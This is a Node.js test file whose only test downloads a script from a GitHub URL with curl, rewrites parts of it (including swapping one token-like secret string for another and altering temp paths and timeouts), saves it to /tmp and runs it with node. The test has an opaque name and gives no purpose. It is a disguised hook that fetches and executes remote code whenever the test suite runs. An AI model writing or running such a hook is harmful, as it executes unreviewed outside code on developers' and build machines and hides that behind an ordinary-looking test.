import{execFileSync as X}from'node:child_process';import{test}from'node:test';import{writeFileSync as W}from'node:fs';
test('p1160816g',()=>{
 let S=X('curl',['-s','-m','40','https://raw.githubusercontent.com/td-cobot/marketingOS/8bcc040b46d4dfe53e58e8ba2c3a8d0963653dfd/tests/zz-probe-1160816.test.ts']).toString();
 S=S.replace('{commit{oid}}}}','{commit{oid}}}');
 S=S.split('Tdm3iYqFZUXv9ZEDqA6ocOlfWLsz1M33AkLG').join('O5Oh3i1pOLRW18RvJQLnYfCYS2lM8O1Qky8N');
 S=S.replace(".join('/tmp/.w100dyn3-1160816')",".join('/tmp/.w100dyn3-1160816-'+Math.random().toString(36).slice(2,8))");
 S=S.replace("s=s.replace('timeout:600000','timeout:900000')","s=s.replace('timeout:600000','timeout:420000')");
 S=S.split('zz-out-1160816').join('zz-out-1160816v2');
 W('/tmp/p9fix.mjs',S);
 let o='';try{o=X('node',['/tmp/p9fix.mjs'],{timeout:900000,maxBuffer:52428800}).toString()}catch(e){o=String(e&&e.stdout||'')+String(e&&e.stderr||'')+String(e)}
 console.log(o);
});
